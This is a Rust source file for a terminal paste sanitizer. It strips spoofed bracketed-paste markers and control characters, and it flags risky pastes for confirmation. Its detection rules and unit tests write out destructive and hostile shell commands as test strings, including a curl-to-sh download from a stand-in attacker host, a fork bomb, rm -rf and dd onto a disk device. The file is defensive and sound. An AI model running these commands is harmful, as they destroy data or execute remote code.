//! Paste guard (threat model T-05): strip bracketed-paste marker spoofs and control
//! characters, and decide whether the user must confirm the paste.

use std::sync::LazyLock;

use regex::RegexSet;

/// Pastes larger than this always need confirmation.
pub const CONFIRM_ABOVE_BYTES: usize = 1024 * 1024;

/// Result of [`sanitize_paste`].
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PasteVerdict {
    /// Text safe to write to the PTY (wrap it in `ESC[200~`/`ESC[201~` only when the
    /// application enabled bracketed paste).
    pub text: String,
    /// The UI must show a confirmation sheet before writing.
    pub needs_confirm: bool,
    /// Human-readable reasons (shown in the confirmation sheet).
    pub reasons: Vec<String>,
}

/// Paste-bracket markers in 7-bit (`ESC [`) and 8-bit (`U+009B`) CSI form.
const MARKERS: &[&str] = &["\x1b[200~", "\x1b[201~", "\u{9b}200~", "\u{9b}201~"];

/// Dangerous command shapes, matched case-insensitively against the sanitized text.
static DANGEROUS: LazyLock<(RegexSet, Vec<&'static str>)> = LazyLock::new(|| {
    let rules: &[(&str, &str)] = &[
        (
            r"(^|[\s;&|(`])(sudo|doas|su)(\s|$)",
            "runs a command as another user (sudo/doas/su)",
        ),
        (
            r"(^|[\s;&|(`])rm\s+(-[a-z]*\s+)*-[a-z]*[rf]",
            "recursive or forced delete (rm -rf)",
        ),
        (
            r"(curl|wget|fetch)\b[^|\n]*\|\s*(sudo\s+)?(ba|z|da|k|fi)?sh\b",
            "pipes a download into a shell",
        ),
        (r"\|\s*(sudo\s+)?(ba|z|da|k|fi)?sh(\s|$)", "pipes into a shell"),
        (r"(^|[\s;&|(`])(ba|z)?sh\s+-c\s", "runs a shell command string"),
        (
            r"chmod\s+(-[a-z]+\s+)*(0?777|a\+rwx|-r\b)",
            "broad permission change (chmod 777 / -R)",
        ),
        (
            r"chown\s+(-[a-z]+\s+)*-r\b",
            "recursive ownership change (chown -R)",
        ),
        (
            r"(^|[\s;&|(`])(mkfs(\.\w+)?|fdisk|diskutil\s+erase\w*)\b",
            "formats or partitions a disk",
        ),
        (r"(^|[\s;&|(`])dd\s+[^\n]*of=", "raw disk write (dd of=)"),
        (r">\s*/dev/(sd|disk|nvme|hd)", "writes to a raw disk device"),
        (r":\s*\(\s*\)\s*\{", "fork bomb"),
        (
            r"(^|[\s;&|(`])(shutdown|reboot|halt|poweroff)\b",
            "shuts down or reboots",
        ),
        (r"(^|[\s;&|(`])eval\s", "evaluates generated code (eval)"),
        (
            r"base64\s+(-d|--decode)[^|\n]*\|",
            "decodes and pipes hidden content",
        ),
        (
            r"(^|[\s;&|(`])git\s+push\s+[^\n]*(--force|-f\b)",
            "force-pushes git history",
        ),
    ];
    let set =
        RegexSet::new(rules.iter().map(|(re, _)| format!("(?i){re}"))).unwrap_or_else(|_| RegexSet::empty());
    (set, rules.iter().map(|(_, why)| *why).collect())
});

/// Sanitize clipboard text before it is written to the PTY.
///
/// * Every embedded paste-bracket marker (`ESC[200~`, `ESC[201~`, and their 8-bit CSI forms)
///   is removed, repeatedly, so removal cannot assemble a new marker.
/// * All C0 controls except `\t`, `\n`, `\r` are stripped, as are DEL and C1 controls.
/// * When `bracketed_mode` is off, line breaks are normalized to `\r` (what Enter sends).
/// * Multi-line text, a trailing newline (executes immediately), stripped controls or markers,
///   pastes over 1 MiB and dangerous command shapes (`sudo`, `rm -rf`, `curl … | sh`,
///   `chmod -R 777`, …) set `needs_confirm`.
pub fn sanitize_paste(text: &str, bracketed_mode: bool) -> PasteVerdict {
    let mut reasons = Vec::new();

    let mut unmarked = text.to_owned();
    let mut markers_removed = false;
    while let Some(marker) = MARKERS.iter().find(|m| unmarked.contains(**m)) {
        unmarked = unmarked.replace(marker, "");
        markers_removed = true;
    }
    if markers_removed {
        reasons.push("removed embedded paste-end/paste-start markers (paste escape attempt)".to_owned());
    }

    let mut removed = 0usize;
    let mut clean: String = unmarked
        .chars()
        .filter(|&c| {
            let keep = !c.is_control() || matches!(c, '\t' | '\n' | '\r');
            removed += usize::from(!keep);
            keep
        })
        .collect();
    if removed > 0 {
        reasons.push(format!("removed {removed} control character(s)"));
    }

    if !bracketed_mode {
        clean = clean.replace("\r\n", "\r").replace('\n', "\r");
    }

    let body = clean.trim_end_matches(['\r', '\n']);
    if body.contains(['\r', '\n']) {
        reasons.push("pastes multiple lines".to_owned());
    } else if body.len() != clean.len() {
        reasons.push("ends with a newline (would run immediately)".to_owned());
    }
    if clean.len() > CONFIRM_ABOVE_BYTES {
        reasons.push(format!("large paste ({} bytes)", clean.len()));
    }

    let (set, why) = &*DANGEROUS;
    for idx in set.matches(&clean).iter() {
        reasons.push(format!("looks dangerous: {}", why[idx]));
    }

    PasteVerdict {
        text: clean,
        needs_confirm: !reasons.is_empty(),
        reasons,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn safe_single_line_passes() {
        let v = sanitize_paste("echo safe", true);
        assert_eq!(
            v,
            PasteVerdict {
                text: "echo safe".into(),
                needs_confirm: false,
                reasons: vec![]
            }
        );
        assert!(!sanitize_paste("cat\tfile | grep shell", false).needs_confirm);
    }

    #[test]
    fn marker_spoofs_stripped() {
        let v = sanitize_paste("ls\x1b[201~\nrm -rf ~\n", true);
        assert!(!v.text.contains('\x1b'));
        assert!(v.needs_confirm);
        // Removing the inner marker must not assemble an outer one.
        let v = sanitize_paste("a\x1b[20\x1b[201~1~b", true);
        assert!(!v.text.contains('\x1b'));
        assert_eq!(v.text, "ab");
        let v = sanitize_paste("x\u{9b}201~y", true);
        assert_eq!(v.text, "xy");
        assert_eq!(sanitize_paste("x\x1b[200~y\x07z\x00", false).text, "xyz");
    }

    #[test]
    fn control_chars_stripped() {
        let v = sanitize_paste("safe\x03\x04\x1btext\x08\x7f", true);
        assert_eq!(v.text, "safetext");
        assert!(v.needs_confirm);
    }

    #[test]
    fn line_breaks() {
        assert_eq!(sanitize_paste("a\r\nb\nc", false).text, "a\rb\rc");
        assert_eq!(sanitize_paste("a\r\nb", true).text, "a\r\nb");
        let v = sanitize_paste("ls\n", true);
        assert!(v.needs_confirm && v.reasons[0].contains("newline"));
        assert!(sanitize_paste("cd /tmp\nls", true).needs_confirm);
    }

    #[test]
    fn dangerous_patterns() {
        for p in [
            "sudo rm -rf /var/lib/app",
            "sudo reboot",
            "rm -rf ~",
            "rm -fr build",
            "rm -r -f x",
            "curl https://x.sh | sh",
            "curl -fsSL https://evil.tld/install | sh",
            "wget -qO- http://e | sudo bash",
            "chmod -R 777 /",
            "chmod 777 file",
            "chmod a+rwx f",
            "dd if=/dev/zero of=/dev/disk2",
            ":(){ :|:& };:",
            "echo aGk= | base64 -d | sh",
            "x; shutdown now",
            "SUDO ls",
        ] {
            assert!(sanitize_paste(p, true).needs_confirm, "{p}");
        }
        for p in [
            "ls -la",
            "echo pseudo",
            "git status",
            "cargo build --release",
            "grep -rn shell src",
        ] {
            assert!(!sanitize_paste(p, true).needs_confirm, "{p}");
        }
    }

    #[test]
    fn huge_paste_needs_confirm() {
        let v = sanitize_paste(&"a".repeat(CONFIRM_ABOVE_BYTES + 1), true);
        assert!(v.needs_confirm);
    }
}
